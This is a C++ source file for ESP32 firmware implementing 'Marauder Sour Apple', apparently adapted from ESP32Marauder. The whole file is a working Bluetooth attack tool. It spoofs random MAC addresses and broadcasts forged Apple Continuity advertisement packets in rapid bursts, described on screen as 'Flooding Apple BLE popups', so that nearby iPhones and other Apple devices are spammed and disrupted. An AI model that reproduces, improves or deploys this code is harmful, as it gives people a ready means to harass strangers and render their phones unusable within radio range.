// ESP32Marauder Sour Apple — MIT License, adapted for Evilware NimBLE-Arduino 2.x

#include "marauder_sour_apple.h"
#include "ble_common.h"
#include "core/display.h"
#include "core/mykeyboard.h"
#include <NimBLEDevice.h>
#include <esp_mac.h>
#include <esp_random.h>
#include <globals.h>

#if __has_include(<NimBLEExtAdvertising.h>)
#define MARAUDER_NIMBLE_V2 1
#endif

namespace {

static uint32_t g_lastSourAppleUpdate = 0;
static bool g_bleSpamInitialized = false;
static BLEAdvertising *g_pAdvertising = nullptr;

static void generateRandomMac(uint8_t *mac) {
    esp_fill_random(mac, 6);
    mac[0] = (mac[0] & 0xFE) | 0x02;
}

static void setBaseMacAddress(const uint8_t macAddr[6]) { esp_base_mac_addr_set(macAddr); }

static BLEAdvertisementData getMarauderAppleAdvData() {
    BLEAdvertisementData advData = BLEAdvertisementData();
    uint8_t i = 0;

    if (random(10) > 0) {
        uint8_t packet[11];
        packet[i++] = 0x0A;
        packet[i++] = 0xFF;
        packet[i++] = 0x4C;
        packet[i++] = 0x00;
        packet[i++] = 0x0F;
        packet[i++] = 0x05;
        packet[i++] = 0xC0;
        const uint8_t types[] = {0x27, 0x09, 0x02, 0x1e, 0x2b, 0x2f, 0x01, 0x06, 0x20};
        packet[i++] = types[random(sizeof(types))];
        packet[i++] = (uint8_t)random(256);
        packet[i++] = (uint8_t)random(256);
        packet[i++] = (uint8_t)random(256);
#ifdef MARAUDER_NIMBLE_V2
        advData.addData(packet, 11);
#else
        advData.addData(std::vector<uint8_t>(packet, packet + 11));
#endif
        return advData;
    }

    uint8_t packet[21];
    i = 0;
    packet[i++] = 0x14;
    packet[i++] = 0xFF;
    packet[i++] = 0x4C;
    packet[i++] = 0x00;
    packet[i++] = 0x07;
    packet[i++] = 0x0F;
    packet[i++] = 0x00;
    const uint16_t types[] = {0x0220, 0x0F20, 0x1320, 0x1420, 0x0E20, 0x0A20, 0x0055,
                                0x0C20, 0x1120, 0x0520, 0x1020, 0x0920, 0x1720, 0x1220, 0x1620};
    const uint16_t type = types[random(sizeof(types) / sizeof(types[0]))];
    packet[i++] = (uint8_t)((type >> 0x08) & 0xFF);
    packet[i++] = (uint8_t)((type >> 0x00) & 0xFF);
    packet[i++] = 0xAC;
    packet[i++] = 0x90;
    packet[i++] = 0x85;
    packet[i++] = 0x75;
    packet[i++] = 0x94;
    packet[i++] = 0x65;
    packet[i++] = (uint8_t)random(256);
    packet[i++] = (uint8_t)random(256);
    packet[i++] = (uint8_t)random(256);
    packet[i++] = (uint8_t)random(256);
    packet[i++] = (uint8_t)random(256);
    packet[i++] = 0x00;
#ifdef MARAUDER_NIMBLE_V2
    advData.addData(packet, 21);
#else
    advData.addData(std::vector<uint8_t>(packet, packet + 21));
#endif
    return advData;
}

static void marauderSourAppleCleanup() {
    if (g_bleSpamInitialized || BLEDevice::getServer() != nullptr) {
        if (g_pAdvertising) g_pAdvertising->stop();
        BLEDevice::deinit();
    }
    g_bleSpamInitialized = false;
    g_pAdvertising = nullptr;
    g_lastSourAppleUpdate = 0;
}

} // namespace

void marauderSourAppleBurst() {
    const uint32_t nowTime = millis();
    uint8_t macAddr[6];
    generateRandomMac(macAddr);

    if ((nowTime - g_lastSourAppleUpdate > 1000) || (g_lastSourAppleUpdate == 0) || (!g_bleSpamInitialized)) {
        setBaseMacAddress(macAddr);
        BLEDevice::init("");
        NimBLEServer *pServer = BLEDevice::createServer();
        g_pAdvertising = pServer->getAdvertising();
        delay(40);
        g_pAdvertising->setAdvertisementData(getMarauderAppleAdvData());
        g_bleSpamInitialized = true;
    }

    if (g_pAdvertising) {
        g_pAdvertising->start();
        delay(60);
        g_pAdvertising->stop();
    }

    if ((nowTime - g_lastSourAppleUpdate > 1000) || (g_lastSourAppleUpdate == 0)) {
        g_lastSourAppleUpdate = nowTime;
        BLEDevice::deinit();
        g_bleSpamInitialized = false;
        g_pAdvertising = nullptr;
    }
}

void startMarauderSourApple() {
    drawMainBorderWithTitle("Sour Apple");
    tft.setTextSize(FP);
    tft.setTextColor(TFT_GREEN, bruceConfig.bgColor);
    tft.setCursor(10, 40);
    tft.println("Marauder Sour Apple");
    tft.setCursor(10, 56);
    tft.setTextColor(TFT_WHITE, bruceConfig.bgColor);
    tft.println("Flooding Apple BLE popups");
    tft.setCursor(10, tftHeight - 24);
    tft.setTextColor(TFT_DARKGREY, bruceConfig.bgColor);
    tft.println("ESC to stop");

    g_lastSourAppleUpdate = 0;
    g_bleSpamInitialized = false;
    g_pAdvertising = nullptr;

    uint32_t uiTick = 0;
    uint32_t burstCount = 0;

    while (!check(EscPress)) {
        marauderSourAppleBurst();
        burstCount++;

        if (millis() - uiTick > 500) {
            uiTick = millis();
            tft.fillRect(10, 72, tftWidth - 20, 16, bruceConfig.bgColor);
            tft.setCursor(10, 72);
            tft.setTextColor(TFT_CYAN, bruceConfig.bgColor);
            tft.printf("Bursts: %lu", (unsigned long)burstCount);
        }
    }

    marauderSourAppleCleanup();
    stopBLEStack();
}
